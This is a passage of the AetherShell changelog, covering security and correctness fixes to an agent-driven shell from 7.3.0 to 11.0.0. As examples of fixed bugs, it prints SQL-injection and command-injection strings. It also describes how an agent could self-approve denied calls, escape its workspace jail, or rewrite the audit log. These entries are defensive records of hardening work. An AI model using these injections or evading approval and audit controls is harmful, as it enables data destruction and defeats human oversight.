  Verified red: five of its tests report `Crashed("stack overflow")` against an
  unguarded parser.

## [11.0.0] - 2026-09-01

**Major because `Lambda` gained a public field.** `value::Lambda` and
`value::AsyncLambda` now carry `captured`, so any code constructing one with a
struct literal must add it — this repository's own tests and benchmark did.
That is the break a downstream consumer hits, and it is the whole of it: no
function was removed and no behaviour a working script relied on has changed.

Everything else here is a fix. The headline: **closures now capture**, so
currying works instead of silently producing `null`; and **an error handler no
longer reads a stale value** when its variable name is already taken.

### Security — second audit (`docs/security/SECURITY_AUDIT_2026-09-01.md`)

An audit of everything added since 10.0.0: ~790 new lines, three new
cryptographic dependencies and a parser change, some of it written in the same
session that fixed the first audit's findings. Five findings, three fixed.

- **AS-2026-08 — the cipher chain had one non-approved primitive.** AES-256-GCM
  was chosen so the cipher would be FIPS-approved, but key derivation stayed
  Argon2id, which is not. Under `AETHER_FIPS` the key is now derived with
  PBKDF2-HMAC-SHA256 (SP 800-132) at 600,000 iterations and the ciphertext
  carries the tag `AE1F`. Argon2id remains the default: it is the better choice
  against offline cracking, and this is a trade a FIPS deployment makes
  deliberately rather than one imposed on everyone. **Decrypt reads the KDF
  from the envelope, never from the ambient mode**, so turning the mode on or
  off never strands existing ciphertext.
- **AS-2026-09 — the envelope version was not authenticated.** Both versions
  used the same AAD, so a swapped tag was rejected only because the two KDFs
  produce different keys — a consequence, not a property. Each version now has
  its own AAD, making the rejection structural. `AE1`'s AAD is unchanged: 10.0.0
  shipped ciphertext authenticated under exactly those bytes.
- **AS-2026-11 — the audit sink was outside the jail's protection.**
  `is_audit_artifact` knew only about the log, so a sink placed inside the
  workspace was an ordinary writable file. It is now an audit artifact too.

### Added

- **`AETHER_AUDIT_SINK`** mirrors every audit entry to an append-only
  destination — a FIFO drained by a collector, a WORM mount, a path where the
  shell has append but not write. This is the supported mitigation for the one
  residue of AS-2026-02: in-process code holds the chain key and can forge with
  it, and no in-process scheme fixes that. The integrity comes from what is
  behind the path, not from the shell; the sink is byte-identical to the log,
  so it verifies with the same chain check.

### Fixed

- **Two tracked `test-scripts/` files never ran**, failing the same two ways
  the examples did: a multi-statement lambda body, and a binding over a module
  name. `tests/shipped_scripts_parse.rs` now covers that directory too.
- **A shipped example was excluded from the repository by `.gitignore`.** The
  `*_test.ae` pattern, listed under "Temporary files", was unanchored and also
  swallowed `examples/99_comprehensive_test.ae` — a numbered example that
  therefore reached nobody and that no CI run ever executed. Anchored to the
  repository root.

- **AS-2026-13 — lambdas captured nothing, so currying silently failed.**
  `fn(factor) => fn(x) => x * factor` lost `factor` the moment the outer call
  returned. Arithmetic errored on the resulting `Null`; **concatenation did
  not** — `"v: " + f` produced `"v: null"`, a wrong answer with no error.

  A lambda now captures the free variables of its body as a
  `BTreeMap<String, Value>`, which keeps `Serialize`, `Deserialize` and
  `PartialEq` intact where an environment handle would have broken them. Only
  names already bound are captured, so a lambda referring to a binding
  introduced later still resolves dynamically; parameters win over captures;
  and captures are restored after the call.

- **AS-2026-14 — capturing by value would have made `let mut` updates
  invisible.** Caught while testing the fix above, before it shipped: a
  snapshot of a mutable binding changes what existing scripts do. `let mut`
  bindings are not captured. This needed a distinction `Env` did not draw —
  `set_var_unchecked` marks every internal binding mutable, including lambda
  parameters — so user-declared mutability is now tracked separately.

- **AS-2026-15 — `catch e` silently failed to bind when the name was taken.**
  Pre-existing, and unrelated to the above:

  ```text
  let e = "outer"
  try { throw "boom" } catch e { e }     # -> "outer"
  ```

  The binding used `set_var`, which refuses to overwrite an immutable variable,
  and the error was discarded — so the handler read whatever was there before.
  An error handler returning a stale value is worse than one that fails
  loudly. The catch variable is now installed like a lambda parameter and the
  previous binding restored.

- **AS-2026-10 — the string limit now applies to every string operation**, not
  just repetition, so `a + a` can no longer walk past it.

### Known limitations

- **No global allocation bound.** No single string can exceed 8 MiB, but total
  memory is not bounded: an array of many strings, or a deep recursion each
  level of which allocates, is limited only by the call-depth cap. Measured,
  and true before this release too.
- **The browser (wasm) evaluator does not implement closure capture.**
  `src/wasm.rs` is a separate interpreter from the native `eval.rs`, so
  currying behaves there as it did everywhere before this release.
- **An undefined variable interpolates as `null`** (AS-2026-12), consistent
  with the language's existing treatment of undefined names. A misspelled
  *field* or *function* is loud; a misspelled variable is not.

## [10.1.0] - 2026-09-01

Everything here was found by **running what we ship** — the binary, the 57
example scripts, the Homebrew formula — rather than by reading it. Nothing in
this release was reported by a user; all of it had been shipping.

If you are on 10.0.0, upgrade: it contains a crash and writes escape codes into
pipes.

### Fixed — crashes and data loss

- **Printing long non-ASCII text crashed the shell.** `value::pretty::truncate`
  sliced on a *byte* index, so any output long enough to be elided whose 80th
  byte fell inside a multi-byte character aborted the evaluator:
  `end byte index 80 is not a char boundary; it is inside '─'`. Five shipped
  examples did it, because a row of box-drawing characters is the obvious way
  to draw a banner; emoji and CJK did it too. Truncation now counts characters,
  which also makes the limit mean what it says — 80 bytes of CJK is 26 glyphs.
- **`print` truncated output at 80 characters and discarded the rest.** A
  shell's `print` is how a script produces output; it now renders the whole
  value. `debug` and `trace` keep the inline cap, which is what it was for.
- **ANSI escape codes were written into pipes and files.** The colour decision
  consulted `config.colors.enabled` and never asked where the output was going,
  so `ae -c '1 + 2' > out` wrote `\x1b[38;2;180;142;173m3\x1b[39m` and
  `n=$(ae -c '1 + 2')` captured escapes. There is now one policy — `NO_COLOR`,
  then `FORCE_COLOR`/`CLICOLOR_FORCE`, then whether the stream is a terminal,
  then the config — asked separately for stdout and stderr, because the two are
  redirected independently.
- **String interpolation leaked Rust's `Debug`.** `"x: ${r}"` produced
  `x: Record({"a": Int(1)})`. A hole that failed to *parse* was also emitted as
  literal text, so `"${msg.from}"` printed itself and read as success.

### Fixed — the parser could change what a program means

- **A statement could swallow the statement after it.** The parser has two
  loops that slurp space-separated word-call arguments, and only one checked
  that the arguments were on the same line as the callee. So

  ```text
  let hi = 1
  hi
  print("second")
  ```

  parsed as `hi(print, "second")`. The silent form was worse than the loud one:
  with a one-argument call the program simply did something else, and with two
  the error was `expected ')'` pointing at a comma on a line the author had no
  reason to suspect. Word-calls still take arguments on their own line — that
  property is pinned by its own test.

### Added — primitives the language was missing

Each of these was assumed by shipped examples and did not exist.

- **`str(v)` / `to_string(v)`** — there was no way to convert a value to a
  string at all. 41 example sites called a `str()` that has never existed. It
  uses the same renderer as `print` and `${…}`, so the three agree.
- **`"=" * 50`** repeats a string — how every example draws a rule, previously
  `unsupported op`. Capped at 8 MiB so a typo cannot allocate gigabytes.
- **`"hit: " + true`** — `Str + Int` and `Str + Float` were special-cased while
  `Bool`, `Null`, `Array` and `Record` fell through to an error. Any value now
  concatenates with a string, rendering as the user would see it.
- **Async lambdas can see their enclosing scope.** `await` evaluated the body
  in a fresh `Env`, so an async lambda could not call a function defined beside
  it. Plain lambdas bind into the caller's environment, which is why this went
  unnoticed. Parameters are saved and restored, so a parameter name no longer
  clobbers an outer binding.

### Fixed — diagnostics

- **`let user = 1` said "Cannot reassign immutable variable"**, sending you to
  look for an earlier `let` that does not exist. `user` is a module name; the
  message now says so and names the fix.

### Fixed — packaging and licensing

- **The Homebrew formula declared Apache-2.0 for AGPL-3.0-or-later code** —
  permissive versus copyleft, not a typo. `web/package.json` said MIT and an
  example plugin said Apache-2.0. Every declared licence in the repository is
  now AGPL-3.0-or-later.
- **The formula could not have installed anyone**: it pinned `v0.2.0`, carried
  a literal `PLACEHOLDER_SHA256`, ran `ae completions` (no such subcommand —
  that aborts the install), and its test asserted a `--json` flag that does not
  exist. Every remaining assertion in it was executed against the real binary
  before being written down.

### Examples

**All 57 shipped scripts now run; 25 of them failed before.** Seven used
`/* */` block comments the parser has never accepted. Others called APIs that
never existed (`a2a_create_bus`, `nanda_coordinator`, `agents_run_sync`,
`mcp_server_start` used as an object), used `--model` flag syntax the parser
does not have, `filter` for `where`, `http` for `http.json_post`, `group` given
a lambda instead of a property name, or bound variables over module names. The
six that need an AI provider or a running server now detect that and skip with
an explanation instead of failing partway through.

`docs/EXAMPLES_TEST_REPORT.md` recorded 68% of examples broken in October 2025,
at v0.1.0. Ten major versions later nobody had acted on it.

### Testing

Six new files, each verified red before green: `shipped_scripts_parse`,
`unicode_does_not_panic`, `output_is_pipeable`, `statement_boundaries`,
`language_primitives`, and `vscode_extension_agreement`. Four of the five
statement-boundary tests fail without the parser guard, and the one that passes
is "word-calls still work" — the property the fix must not break.

Suite: **2,138 passing across 137 binaries**, 38 VS Code extension tests,
57/57 shipped scripts running, clippy `-D warnings` and fmt clean, green on
Linux, macOS, Windows and wasm32.

## [10.0.0] - 2026-08-31

Closes the two findings 9.0.0 left open on purpose. Both fixes are breaking, and
that is why they waited for a major release rather than being slipped into a
patch: one changes a ciphertext format, the other changes what
`verify_audit` will accept.

### Breaking

- **`crypto.encrypt` produces a new, authenticated format.** Output is now
  `AE1.<salt>.<nonce>.<body>` — AES-256-GCM with an Argon2id-derived key —
  instead of `openssl enc -aes-256-cbc` base64. Ciphertext written by 9.x and
  earlier **is refused by default** with `E_DECRYPT_UNAUTHENTICATED`; set
  `AETHER_CRYPTO_LEGACY_DECRYPT=1` to read it, then re-encrypt.
  **This is deliberately loud.** Accepting the old format silently would hand an
  attacker a downgrade: strip the `AE1.` envelope and its tag from a modern
  ciphertext and the unauthenticated path would take it without complaint. The
  refusal names the variable, so recovering genuinely old data is one step.
- **`verify_audit` refuses a chain whose keying does not match the verifier.** A
  keyed verifier rejects unkeyed entries, and an unkeyed verifier now reports —
  rather than silently accepts — a log whose entries are keyed. Both directions
  are downgrades if allowed to pass.
- **`safety::truthy_env` is now public**, and `safety::verify_audit_with`,
  `safety::audit_key` are new.

### Security

- **AS-2026-04 — `crypto.encrypt` was unauthenticated (CWE-353, CWE-327).**
  CBC is malleable: a modified ciphertext decrypted to modified plaintext and
  the caller could not tell. `openssl enc` cannot do AEAD at all — 3.5.7 answers
  `enc: AEAD ciphers not supported` — so the cipher moved in-process to
  AES-256-GCM, key derived by Argon2id, salt and nonce fresh per message.
  Poly1305 verifies the tag before any plaintext is released, so "it decrypted"
  finally means "it was not modified".

  Three things came free with dropping the subprocess: **AS-2026-03 no longer
  applies to these builtins** (no child, so no password handed to a child
  environment); `crypto.encrypt` **works on Windows**, where the `#[cfg(unix)]`
  openssl path had been returning `E_UNIMPLEMENTED`; and there is no longer an
  external CLI whose version determines whether the shell can encrypt.

- **AS-2026-02 — the audit chain was unkeyed (CWE-345, CWE-732).** A chain
  anyone can recompute is evidence against corruption, not against an author:
  the audited party could truncate the log and rewrite it end to end with a
  fresh, internally consistent chain that verified clean. The chain is now
  HMAC-SHA256 when a key is configured via `AETHER_AUDIT_KEY` (hex or raw,
  32-byte minimum) or `AETHER_AUDIT_KEY_FILE`.

  The key is read **once** and then removed from the process environment, so no
  spawned child inherits it. That is load-bearing rather than tidy: an approved
  `Exec` that could read the key could forge with it, which would leave the
  chain exactly as unkeyed as before. Each entry carries a `key_id` so rotation
  reads as rotation rather than as tampering, and the `mac` label lives inside
  the tagged core so it cannot be relabelled away.

  Keying is **opt-in** — with no key configured the chain stays plain SHA-256.
  A control that needs somewhere to put a key cannot invent that somewhere on
  the operator's behalf, and a key stored next to the log would be theatre.

- **Audit-log tampering is now detected at the next append**, not only at the
  next offline verify. The audit layer compares the file's tail against what
  this process last wrote and, when they diverge, writes a chained
  `audit_chain / tamper-detected` entry recording the hash the chain was
  expected to continue from. A truncation by an approved `Exec` — which no jail
  rule can prevent — therefore leaves a permanent marker instead of a
  clean-looking file. The tail read is bounded to 64 KiB, so it stays O(1) in
  log size.

### Fixed

- **`chacha20` 0.10.1 was yanked** and reached the tree through `rand`, which
  backs `crypto.uuid` and the API-key generator. Moved to 0.10.2.

### Known limitations

- **Nothing in-process can defend the audit log against in-process code.**
  Whatever key this process appends with, it can forge with. Keying defends
  against anyone with only *write* access — an approved `Exec`, an offline edit.
  Defending against the shell itself needs an append-only sink it cannot
  rewrite (remote syslog, a WORM mount), which is a deployment decision.
- **One primitive in the new cipher chain is not FIPS-approved: the Argon2id
  KDF.** AES-256-GCM was chosen over the more usual ChaCha20-Poly1305 precisely
  so the cipher stays approved; the KDF is a considered trade of certification
  for resistance to offline password cracking, unchanged from what `auth.rs`
  already used. `docs/security/FIPS_140-2_COMPLIANCE.md` now states this instead
  of claiming approved algorithms throughout.
- **The `AETHER_FIPS` gate still covers hashes only** — ciphers, key derivation
  and DRBGs are not gated by it.

### Testing

Sixteen new assertions across two files. `tests/crypto_authenticated.rs` covers
the round trip, modification of each envelope field, the wrong password,
salt/nonce freshness, the envelope-strip downgrade, and availability on every
platform. `tests/audit_chain_keyed.rs` builds the exact forgery the finding
described, asserts it *does* pass an unkeyed verifier — so the test cannot
quietly become vacuous — and then that a keyed one refuses it.

## [9.0.0] - 2026-08-27

**Major, and the reason is concrete rather than ceremonial:** 114 `pub fn` were
removed from the library surface, and two documented agent-mode workflows changed
shape. Both are breaking under semver.

### Breaking

- **`approve()` is refused in agent mode.** §7.2 documented the loop as
  `E_NEEDS_APPROVAL` → `approve(token)` → re-run, and that loop is right for a
  human at a REPL and wrong for an agent: the agent holds the token it was just
  refused with. Demonstrated end to end, then closed. Human mode is untouched;
  the out-of-band `AETHER_APPROVE` / `AETHER_APPROVE_ALL` channel, set by
  whoever launches the agent, still works.
  **Consequence: `plan`/`apply` is no longer self-service for an agent.**
- **`mv`, `move_file`, `file_move` and `file_rename` are `Destructive`**, so
  agent mode asks for approval before a move. `fs::rename` removes the source and
  can overwrite the destination; `file_delete_lines` was already `Destructive`
  for altering a file in place, and moving one over another is not the smaller
  act.
- **114 `pub fn` removed** from the library. The builtin bodies are reached
  through the dispatcher; exporting them let callers bypass the gate.
- **112 unreachable builtin implementations deleted** (`vm_*`, `wsl_*`,
  `virsh_*`, `firewall_*`, `hyperv_*`, `container_*` and others). Measured by
  transitive reachability from the dispatch table: none was registered, so none
  was callable. `builtins.rs` is 3,395 lines shorter.
- **`AGENTS.md` no longer advertises six modules that never existed.**
  `vm.list()`, `hyperv.list()`, `virsh.list()`, `wsl.exec()`,
  `firewall.rules()` and `container.ps()` had always returned "unknown builtin";
  the deletion exposed that rather than causing it. The matching transpiler
  shorthands, module sigils and PowerShell cmdlet mappings went with them.

### Security

Eleven issues found by asking one question of the codebase — *where does a value
reach something that parses it?* — and seven more from a framework audit against
CWE, MITRE ATT&CK, NIST FIPS and CMMC 2.0 (`docs/security/SECURITY_AUDIT_2026-08-26.md`).

- **Command execution through `web.open_url` (CWE-78).** The Windows branch ran
  `cmd /C start <url>`; `cmd` splits on `&`, and Rust quotes an argument only
  when it contains a space or a quote. `http://example.com&echo.>marker.txt`
  created the file. A blocklist cannot fix this — `&` is the query-string
  separator, so the dangerous character is legal data — so the shell was removed
  from the path entirely.
- **`web.open_url` was an unapproved `Exec`** classified `Network`: default-allow
  in agent mode, unmetered, and outside the `AETHER_NET_ALLOW` egress allowlist.
- **Three workspace-jail escapes (CWE-22, CWE-732).** `web.download` and
  `wget_download` wrote past the jail; six builtins (`file_edit`, `file_insert`,
  `file_patch`, `file_backup`, `session_export`, `file_move`) wrote outside it
  under a *read* label; `copy_file` overwrote files the jail refused `file_write`.
- **Option injection (CWE-88)** across `git`, `ssh`, `scp`, `tar`, `zip`,
  `curl`, `openssl` and `find`. `reject_option_like` went from 11 call sites to
  43, and the check moved *into* `guard_network` so every network builtin
  inherits it at the one door they already pass through.
- **An agent could approve its own denied call (CWE-863).** See Breaking.
- **The audit log lived inside the jail it audits (CWE-345, CWE-732).** It
  defaults to `<workspace>/.ae/audit.log` — the region the agent may write — and
  the chain is unkeyed, so it could be rewritten end to end with a consistent
  chain that `audit_verify()` accepts. The jail now refuses guarded writes to the
  log and its directory. **Partial:** an approved `Exec` can still reach it and
  the chain remains unkeyed; keying it needs key management and stays open.
- **Secrets on helper-process command lines (CWE-214).** `crypto_password_hash`
  now reads from stdin; `crypto_encrypt`/`crypto_decrypt` pass through the child
  environment. `/proc/<pid>/environ` is owner-readable where `cmdline` is
  world-readable.
- **`crypto_uuid`'s fallback was a clock wearing a v4 label (CWE-330).**
  Measured: three of five groups constant, **zero bits of randomness**. Now uses
  the same CSPRNG as the API-key path.
- **Modulo bias in `crypto_random_string` (CWE-1241).** Measured at 0.0045 bits
  per character; now rejection sampling on both platforms.
- **`crypto_decrypt` reported a decryption failure as `E_UNIMPLEMENTED`** —
  telling a caller with a tampered ciphertext that openssl was not installed. For
  an unauthenticated cipher that rejection is the only detection channel there
  is. Now `E_DECRYPT_FAILED`.
- **`sql_column_type`** validates the `CREATE TABLE` column type, closing the
  last unvalidated SQL interpolation.

### Fixed

- **`mkdir` never created anything.** `mkdir`, `mkdirp` and `file_mkdir` were
  registered at dispatch index 532 while the reserved placeholder run began
  there — an off-by-one in a comment — so all three returned `Ok(Null)` and did
  nothing, while `bi_file_mkdir` sat written and referenced by nothing.
- **Five stale `SELF_GUARDED` entries** exempted names from `guard_dispatch`
  whose implementations no longer guarded anything.
- **A dangling module alias**: `input.number` resolved to nothing.

### Known limitations

- **`crypto_encrypt` provides confidentiality, not integrity** (AS-2026-04).
  OpenSSL 3.5.7 answers `enc: AEAD ciphers not supported`, so `-aes-256-gcm` is
  unreachable through this path. The alternatives are a dependency that breaks
  every existing ciphertext, or a hand-rolled construction. Deferred to a release
  where the format break can be versioned and announced.
- **The FIPS gate covers hashes only.** Verified complete for those — three of
  three call sites, three independent ways — but ciphers, key derivation and
  DRBGs are not gated by `AETHER_FIPS`, and the cryptography is delegated to the
  host, so any validated-module boundary is the operating system's.

### Testing

Fourteen new mechanical ratchets, each verified red before green, covering:
shell-spawn gating, option injection, write-evidence versus effect label, the
workspace jail for downloads and for `WriteLocal`, placeholder dispatch rows,
approval self-grant, and audit-log tampering. Suite: **2,003 passing across 125
binaries**, clippy `-D warnings` and fmt clean, green on Linux, macOS and Windows.


---

### Also in this release — the earlier remediation-tracker audit

This work was sitting under `[Unreleased]` and ships as part of 9.0.0.

Security work found by auditing `docs/security/REMEDIATION_TRACKER.md` against
the code. Two of its fifteen itemised findings were live vulnerabilities; both
were marked NOT STARTED and both were accurate.

### Security

- **SQL injection in the kv store (CWE-89).** `db_kv_*` built SQL with
  `format!`, so a key could rewrite the query. Demonstrated, not theorised:
  `db_kv_get(db, "x' OR '1'='1")` returned another key's value, and
  `db_kv_delete(db, "z'; DELETE FROM kv; --")` emptied the table. `db_kv_set`
  already escaped the *value* and not the key — the technique was known and
  applied to one of two interpolations on the same line. Fixed with
  `safety::sql_literal` / `sql_identifier`.
- **The MCP HTTP server executed builtins unauthenticated.** `POST
  /mcp/v1/tools/:name/execute` runs any builtin, there was no authentication,
  and CORS defaulted on. A page on another origin read `C:/Windows/win.ini` off
  the disk. Now requires a bearer token on every route except `/health`,
  minted and printed at startup; CORS defaults off.
- **RUSTSEC-2026-0258** (`h2`, unbounded empty DATA frames) was present twice
  and `cargo audit || true` had never reported it. Removed by updating one
  instance and dropping `jsonschema`'s default `resolve-http` feature, which
  pulled the other through reqwest 0.11 → hyper 0.14.
- **A non-loopback bind is now refused** unless `AETHER_ALLOW_REMOTE_BIND=true`.
- **Security headers** on both HTTP servers: `nosniff`, `X-Frame-Options`, CSP,
  `no-referrer`, `no-store`.

### Changed

- `cargo audit`, `cargo deny` and the SBOM job can now fail the build. Every
  scanner previously ended in `|| true`, so Security Audit reported green
  regardless of findings. gitleaks stays non-blocking pending a git-history
  triage, which the workflow now states.
- `effect_of` distinguishes a classification from its fall-through, surfaced as
  `effect_declared`. No builtin was explicitly classified `Pure`, so
  `x-effect: pure` meant "unclassified" for all of them.
- 55 builtins that read local state (`ls`, `cat`, `grep`, `env_*`, …) are now
  `ReadLocal` rather than `Pure`. No policy change — `Pure` and `ReadLocal` are
  both Allow — but `Pure` also claims referential transparency, which invited
  an agent to cache or reorder them.

### Fixed

- A test race in the global handle store that had CI red on Windows.
- `ls.path`'s field example was only true on the machine that captured it.
- Test isolation: 3 unguarded env-mutating tests and 2 needless `unsafe` blocks.

### Breaking

- The MCP HTTP server requires `Authorization: Bearer <token>`.
- Binding a non-loopback address requires `AETHER_ALLOW_REMOTE_BIND`.
- `db_sqlite_delete` / `_count` / `_create_table` / `_to_json` reject table
  names that are not plain identifiers.
- The `jsonschema` feature no longer resolves remote `$ref` URLs.

## [8.0.0] - 2026-08-17

A major version because `ai_convert_model` changes shape. See **Changed**.

### Added

- **The NERVOSYS stack: AI traffic routes through IronGate.** AetherShell is a
  frontend; deciding which model serves a request is a routing problem, and
  routing belongs to [IronGate](https://github.com/nervosys/IronGate), which
  reaches [IronWorks](https://github.com/nervosys/IronWorks) for local inference
  and IronWorks in turn reaches [IronVault](https://crates.io/crates/ironvault)
  for weights.

  - `ProviderType::IronGate` / `Provider::IronGate` — scheme `irongate:` with
    aliases `gate:` and `iron:`. OpenAI-compatible on the wire, so it needs no
    adapter of its own; what differs is where the request goes next. Tools,
    streaming and vision are all declared, because the gateway's IR carries them
    and it negotiates capability per target.
  - `AETHER_AI=irongate` routes every AI call through it. With `AETHER_AI`
    **unset**, a reachable gateway is now used rather than erroring — the probe
    carries a 2s timeout, so the existing "no provider configured" message still
    arrives promptly when nothing is running.
  - Backend detection probes the gateway **first**, so `AETHER_AI=auto` prefers
    routing over a direct connection that would bypass every budget ceiling and
    circuit breaker the operator configured.
  - `ai_gateway()` reports the gateway's state and the per-target circuit
    detail behind it. An unreachable gateway returns `reachable: false` rather
    than an error, so `ai_gateway().reachable` is writable.
  - `IRONGATE_URL`, `IRONGATE_MODEL` (default `auto`), `IRONGATE_API_KEY`.
    The default endpoint matches IronGate's own `[server] port = 7700`.

- **IronVault is the model store and conversion module.** `vault_models()`,
  `vault_conversions()`, `vault_convert({name, to_format, quantization?,
  output?, validate?})`, reached through the `iv` CLI and `IRONVAULT_BIN`.

  The CLI rather than the crate on purpose: `ironvault` declares
  `rust-version = "1.89"` against AetherShell's 1.88, so taking it as a
  dependency would raise this project's MSRV for every user, including those who
  never touch a model file — and pull a second AES/Argon2/tokio stack into a
  shell binary.

- `ai_local_generate` falls back to the gateway when no in-process backend can
  serve the handle. In this stack "local inference" *means* IronWorks behind
  IronGate, and the default build compiles neither `candle` nor `onnx`, so that
  call previously could only fail. Both paths now report a `backend` field
  naming the engine that actually answered.

### Changed

- **BREAKING: `ai_convert_model` no longer accepts the source/target path form,
  and no longer reports success for a file copy.** Every branch of the in-tree
  converter was `fs::copy` — its own source said *"Simulate conversion by
  copying file"* — after which it returned `success: true` with a checksum of
  the unchanged bytes. A conversion that silently does nothing is worse than one
  that fails.

  Conversion is IronVault's job in this stack, and IronVault addresses models by
  vault name rather than file path, so there is no correct automatic
  translation. The path form now returns an error naming the replacement:
  `iv add <path> --name <name>` then `ai_convert_model({name, to_format})`.
  `ai_supported_conversions()` likewise answers from the vault instead of an
  in-tree table that advertised capability the shell did not have.

- `ai_gateway`, `vault_models`, `vault_conversions`, `vault_convert` and
  `ai_convert_model` are classified in `effect_of` — `Network` for the gateway
  probe, `Exec` for everything that spawns `iv`. The effect ratchet reads
  `Command::new` in `model_plane::vault_run` and would refuse anything weaker;
  `tests/model_plane.rs` asserts the classifications directly rather than trusting
  the lint's silence.

### Fixed

- **Python SDK 1.5.1** — the version on PyPI does not work. `aethershell 1.5.0`
  was uploaded on 2026-08-10, two days before the flag fix, so the published
  wheel still calls `ae -e <code> --json`; `clap` rejects `-e`, and every
  `eval()` raises `RuntimeError`. Verified by downloading the wheel and reading
  `__init__.py` rather than reasoning from dates.

  PyPI does not permit replacing a release, so this bumps the SDK to **1.5.1**
  (`pyproject.toml`, `__version__`, docs). The rebuilt wheel was checked the
  same way before committing: `-c`/`--deterministic` present, `-e`/`--json`
  absent.

  Publishing it still requires either a **trusted publisher** on PyPI (the
  workflow already uses `pypa/gh-action-pypi-publish` with `id-token: write`, so
  no API token is needed — configure the publisher and the job stops failing) or
  a manual `twine upload`.

  Related: the package name is at least safely owned — `aethershell` on PyPI is
  registered to `contact@nervosys.ai` and points at this repository. The
  supply-chain exposure noted in `release.yml` (docs advertising an unclaimed
  name that anyone could take, with `pip` executing package code at install
  time) is therefore closed.

## [7.4.0] - 2026-08-12

### Added

- **`sort_by` accepts a field name**, not only a lambda:
  `sort_by("size")` alongside `sort_by(fn(r) => r.size)`, and it composes with
  the existing direction argument — `sort_by("size", "desc")`.

  Added after hitting it while using the shell as an agent. The string form is
  what most callers reach for first, and it previously failed *twice over*: the
  argument was silently ignored (only `"desc"`/`"descending"` were recognised)
  and the call then errored for want of a lambda. One wasted round-trip on a
  call that reads as obviously correct.

  The no-key error now names both accepted forms, so an agent that guesses wrong
  learns the call from the failure rather than from a second attempt.

  Limitation, asserted in a test rather than left implicit: `"desc"` and
  `"descending"` stay reserved as the direction, so a field genuinely named
  `desc` must use the lambda form. A missing field yields a `Null` key and sorts
  rather than failing the call, so a partial dataset still works.

## [7.3.3] - 2026-08-12

### Fixed

- **The audit trail redacted the token each entry was about.** 7.3.2 fixed the
  value layer but `redact_json`, which scrubs audit entries at write time, had
  the identical two flaws — so every record of a guarded call read
  `needs_approval` with `detail.token = "[REDACTED]"`. An audit entry that
  cannot say *which* approval was requested cannot be correlated with the grant
  that followed it, which is most of what an audit log is for.

  The rule now lives in one place, `safety::is_capability_token`, used by both
  redaction layers, with a test asserting they agree. Fixing one layer and not
  its sibling is how they came to disagree in the first place — the same mistake
  as classifying by name instead of by evidence.

  Audit entries now record `{"token":"apv_…"}`; a genuine `ghp_…` under
  `auth_token`, a `password`, and secrets nested in containers are still blanked,
  and numeric counts pass through.

  Fourth defect found by driving the shell as an agent, and a direct consequence
  of the previous fix being incomplete.

## [7.3.2] - 2026-08-11

### Fixed

- **Redaction was destroying the agent's own data.** `safety::is_secret_name`
  matches substrings, so `TOKEN` also matched `full_tokens`, `compact_tokens`,
  `page_tokens` and `tokens_in`/`tokens_out`. Those hold **counts**, and blanking
  them made the token-economy surface — the thing this project measures itself
  by — report `[REDACTED]` to agents instead of numbers. `digest()` was the
  clearest casualty: its whole purpose is comparing full against compact size.

- **`plan()` returned an unusable token.** The same rule blanked its `token`
  field while `hint` printed the real `apl_…` alongside it. A caller reading the
  machine-readable field could not complete the documented plan/apply flow at
  all; it would have had to scrape the hint string.

  The fix is narrow and in two parts: a secret is a **string**, so a number under
  a secret-sounding name is left alone; and `apv_`/`apl_` values are
  **capabilities the agent is required to echo back**, not credentials to hide.
  Everything else is unchanged — `tests/redaction_scope.rs` pins both
  directions, including a genuine `ghp_…` credential under a field literally
  named `auth_token`, and a secret nested inside a container.

  Found by driving the shell as an agent. Three defects have now come from using
  it (this, the approval-token collision in 7.3.1, and a journal entry recorded
  for a call the jail refused) against none from reading it.

## [7.3.1] - 2026-08-11

### Security

- **An approval token authorised calls it was never issued for.** The token is a
  hash of the approval descriptor, so anything distinguishing two calls must be
  inside it — but `guard_dispatch` (added in 7.1.0) passed only the **string**
  arguments. `git_clean`'s only argument is a bool, so `git_clean(true)` — a dry
  run that prints what it *would* remove — and `git_clean(false)`, which deletes
  untracked files, hashed to the same `apv_…`. Approving the harmless preview
  silently granted the destructive call, the exact inverse of what
  content-binding exists to guarantee.

  Every argument is now bound into the descriptor, typed
  (`blast_radius.args = [{"Bool": true}]`). Two regression tests cover it: that
  the two tokens differ, and that a granted token admits only the call it was
  issued for.

  Affects 7.1.0–7.3.0 in agent mode. Any builtin whose behaviour is selected by
  a non-string argument was exposed; `git_clean` is the clearest case. Human
  mode was never gated and is unaffected.

  Found by driving the shell as an agent rather than by review — the tokens were
  visibly identical in two consecutive error responses.

### Notes

- The fix initially appeared **not to work**: the rebuilt binary reported the
  same colliding tokens. The binary was 27 minutes older than the sources —
  cargo's fingerprint cache had been corrupted by earlier disk-exhaustion
  failures and was silently skipping the rebuild, so every check was testing
  stale code. Clearing `target/debug/.fingerprint/aethershell-*` restored
  correct builds. Worth knowing on this machine: a test result is only evidence
  about the binary that actually ran.

## [7.3.0] - 2026-08-11

Three limits that had been *stated* rather than fixed. Two were closed by
measurement; the third was closed by using the shell as an agent, which found
two defects nothing else had.

### Changed

- **The ratchet reads the whole crate, not one file.** It scanned
  `builtins.rs` alone, so any effect reached through `security`, `os_tools` or
  another module was invisible — `Command::new` appears in six other modules,
  `fs::write` in ten. "No evidence" meant "no evidence in one file". It now
  reads every `.rs` under `src/` at test time, so a module added later is
  covered without anyone remembering. Six genuinely-acting builtins were found
  and classified: `fs_link`, `fs_symlink`, `git_ignore`, `perm_set`
  (`WriteLocal`), `platform_has_network`, `platform_machine_id` (`ReadLocal`).
  Coverage: **607 classified, 53% falling through** (was 601 / 54%).

- **Follow depth was measured rather than argued.** Depths 2, 3, 4 and 5 all
  report zero outstanding violations, so nothing hides deeper here. Raised to 4
  regardless, since it costs a fraction of a second and removes the question.

- **`x-returns` can now carry an example value** where a field's *format* is
  surprising (`shapes::FIELD_EXAMPLES`), and every example is verified against
  what the builtin really returns.

### Fixed

- **A refused call no longer enters the journal.** A `file_write` blocked by the
  workspace jail still recorded an entry, so `undo()` answered
  `complete: false, skipped: 1` about an operation that never ran — an honest
  report of a fictional entry, which would lead an agent to believe something
  was left unreversed.

- **Four defects in the lint itself**, each caught by disbelieving a result
  rather than by review:

  - a bare `symlink` marker matched the *field* `allow_symlinks`, reporting
    `ls`, `cat`, `head`, `tail` and `read_text` as creating symbolic links;
  - reading the whole tree multiplied name collisions, so delegation through a
    name defined in several modules resolved arbitrarily — ambiguous names are
    now refused rather than guessed, and the count (265) is reported;
  - string literals were scanned as code, so `bi_help`'s help text containing
    `| join("-")` made `help` "open a datagram socket";
  - **and the dangerous one:** blanking strings without handling character
    literals meant `'"'` — 20 occurrences in `builtins.rs` — opened a phantom
